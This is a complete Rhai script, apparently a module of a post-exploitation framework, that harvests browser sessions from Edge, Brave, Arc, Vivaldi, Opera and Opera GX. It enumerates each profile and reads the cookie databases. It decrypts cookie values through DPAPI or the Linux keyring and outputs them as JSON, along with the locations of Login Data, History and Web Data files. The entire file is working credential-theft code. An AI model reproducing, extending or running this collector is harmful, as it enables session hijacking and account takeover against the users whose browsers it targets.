// cred_browsers_extra.rhai - cookie/session collector for Chromium browsers
// beyond Chrome: Edge, Brave, Arc, Vivaldi, Opera, Opera GX.
//
// BLUF: locates each browser's user-data directory, enumerates profiles
// (Default, Profile *), inventories the credential stores (Cookies,
// Login Data, Web Data, History, Local State) and reads the cookie
// database with the same read-only SQLite path as cred_chrome. Per-cookie
// decryption uses the existing native layer: DPAPI on Windows, keyring
// AES on Linux. Full decrypt for these browsers belongs to the A3 layer;
// where it is not available the ciphertext (hex) and all clear metadata
// are emitted with a note saying so. Chrome 127+ app-bound (v20) blobs
// fail DPAPI and are reported undecrypted.
//
// Missing browsers, profiles and stores are reported as absent, never as
// errors. Cookie rows are capped at 500 per profile.
//
// Note: the cookie-row loop lives at script top level on purpose - the
// Rhai engine allows deeper expressions there than inside fn bodies.
//
// Usage:
// cred_browsers_extra -> resolve home from the environment
// cred_browsers_extra <home> -> explicit home directory (tests, images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let max_rows = 500;              // cookie rows per profile

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

// Store file entry: path + size + modified, never the content.
fn store_entry(path) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    let st = internal_stat(path);
    let modified = "0";
    if !st.starts_with("Error") {
        let m = internal_json_get(st, "modified");
        if m != "null" { modified = m; }
    }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"modified\":" + modified + "}";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_browsers_extra: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };
let local = if is_windows { env_or("LOCALAPPDATA", home + sep + "AppData" + sep + "Local") }
    else if is_mac { roaming }
    else { home + sep + ".local" + sep + "share" };

// [tag, user-data root] per platform. Chrome and Firefox stay with
// cred_chrome / cred_firefox ; this matrix covers the rest.
let browsers = [];
if is_windows {
    browsers = [
        ["edge",      local + sep + "Microsoft" + sep + "Edge" + sep + "User Data"],
        ["brave",     local + sep + "BraveSoftware" + sep + "Brave-Browser" + sep + "User Data"],
        ["arc",       local + sep + "Arc" + sep + "User Data"],
        ["vivaldi",   local + sep + "Vivaldi" + sep + "User Data"],
        ["opera",     roaming + sep + "Opera Software" + sep + "Opera Stable"],
        ["opera_gx",  local + sep + "Opera Software" + sep + "Opera GX Stable"],
    ];
} else if is_mac {
    browsers = [
        ["edge",      roaming + sep + "Microsoft Edge"],
        ["brave",     roaming + sep + "BraveSoftware" + sep + "Brave-Browser"],
        ["arc",       roaming + sep + "Arc" + sep + "User Data"],
        ["vivaldi",   roaming + sep + "Vivaldi"],
        ["opera",     roaming + sep + "com.operasoftware.Opera"],
        ["opera_gx",  roaming + sep + "com.operasoftware.OperaGX"],
    ];
} else {
    browsers = [
        ["edge",      roaming + sep + "microsoft-edge"],
        ["brave",     roaming + sep + "BraveSoftware" + sep + "Brave-Browser"],
        ["vivaldi",   roaming + sep + "vivaldi"],
        ["opera",     roaming + sep + "opera"],
    ];
}

print_log("cred_browsers_extra: probing " + browsers.len() + " browser root(s) (" + platform + ")");

let out = "[";
let browsers_present = 0;
let cookies_total = 0;
let decrypted_total = 0;
for b in browsers {
    let tag = b[0];
    let root = b[1];
    if internal_exists(root) != "true" {
        if out != "[" { out += ","; }
        out += "{\"browser\":\"" + tag + "\",\"present\":false}";
        continue;
    }
    browsers_present += 1;

    // Profile discovery: Default plus Profile *.
    let prof_json = "[";
    for e in ls_entries(root) {
        let eisdir = e[1];
        let prof = e[0];
        if !eisdir { continue; }
        if prof != "Default" && !prof.starts_with("Profile ") { continue; }
        let pdir = root + sep + prof;

        // Cookie read: internal_chrome_cookies takes the directory that
        // directly contains the "Cookies" file - <profile>/Network on
        // current builds, <profile> on older ones.
        let cj = internal_chrome_cookies(pdir + sep + "Network");
        if cj.starts_with("Error:") {
            cj = internal_chrome_cookies(pdir);
        }
        let cookies_obj = "{\"present\":false}";
        if !cj.starts_with("Error:") {
            // Row loop at top level; see header note.
            let rows = "[";
            let count = 0;
            let decrypted = 0;
            let i = 0;
            loop {
                let host = internal_json_get(cj, i + ".host");
                if host == "null" || count >= max_rows { break; }
                let enc = internal_json_get(cj, i + ".encrypted_value");
                let plain = "";
                let note = "";
                if enc != "null" && enc != "" {
                    if is_windows {
                        let r = internal_dpapi_decrypt(enc, "");
                        if r.starts_with("Error:") {
                            note = "dpapi_failed (app-bound v20 blobs not supported; A3 decrypt layer)";
                        } else {
                            let t = internal_hex_decode(r);
                            if t.starts_with("Error:") { note = "dpapi_plaintext_not_utf8"; }
                            else { plain = t; decrypted += 1; }
                        }
                    } else {
                        let t = internal_chrome_decrypt_linux(enc);
                        if t.starts_with("Error:") {
                            note = "keyring_decrypt_unavailable (ciphertext emitted raw; A3 decrypt layer)";
                        } else { plain = t; decrypted += 1; }
                    }
                }
                if count > 0 { rows += ","; }
                rows += "{\"host\":\"" + esc(host) + "\",\"name\":\"" + esc(internal_json_get(cj, i + ".name")) +
                        "\",\"expires_utc\":" + internal_json_get(cj, i + ".expires_utc") +
                        ",\"value\":\"" + esc(internal_json_get(cj, i + ".value")) +
                        "\",\"encrypted_value\":\"" + esc(enc) + "\",\"decrypted\":\"" + esc(plain) + "\"";
                if note != "" { rows += ",\"note\":\"" + note + "\""; }
                rows += "}";
                count += 1;
                i += 1;
            }
            rows += "]";
            cookies_total += count;
            decrypted_total += decrypted;
            cookies_obj = "{\"present\":true,\"cookies\":" + count +
                          ",\"decrypted\":" + decrypted + ",\"rows\":" + rows + "}";
        }

        if prof_json != "[" { prof_json += ","; }
        prof_json += "{\"profile\":\"" + esc(prof) +
                     "\",\"cookies\":" + cookies_obj +
                     ",\"login_data\":" + store_entry(pdir + sep + "Login Data") +
                     ",\"web_data\":" + store_entry(pdir + sep + "Web Data") +
                     ",\"history\":" + store_entry(pdir + sep + "History") +
                     ",\"local_storage_leveldb\":" + store_entry(pdir + sep + "Local Storage" + sep + "leveldb") + "}";
    }
    prof_json += "]";

    if out != "[" { out += ","; }
    out += "{\"browser\":\"" + tag + "\",\"present\":true,\"root\":\"" + esc(root) +
           "\",\"local_state\":" + store_entry(root + sep + "Local State") +
           ",\"profiles\":" + prof_json + "}";
}
out += "]";

print_log("cred_browsers_extra: " + browsers_present + " browser(s), " + cookies_total +
          " cookie(s), " + decrypted_total + " decrypted");
return "{\"source\":\"browsers_extra\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"browsers_present\":" + browsers_present +
       ",\"cookies_total\":" + cookies_total + ",\"decrypted_total\":" + decrypted_total +
       ",\"note\":\"ciphertext and clear metadata emitted where the A3 decrypt layer is unavailable\"" +
       ",\"browsers\":" + out + "}";
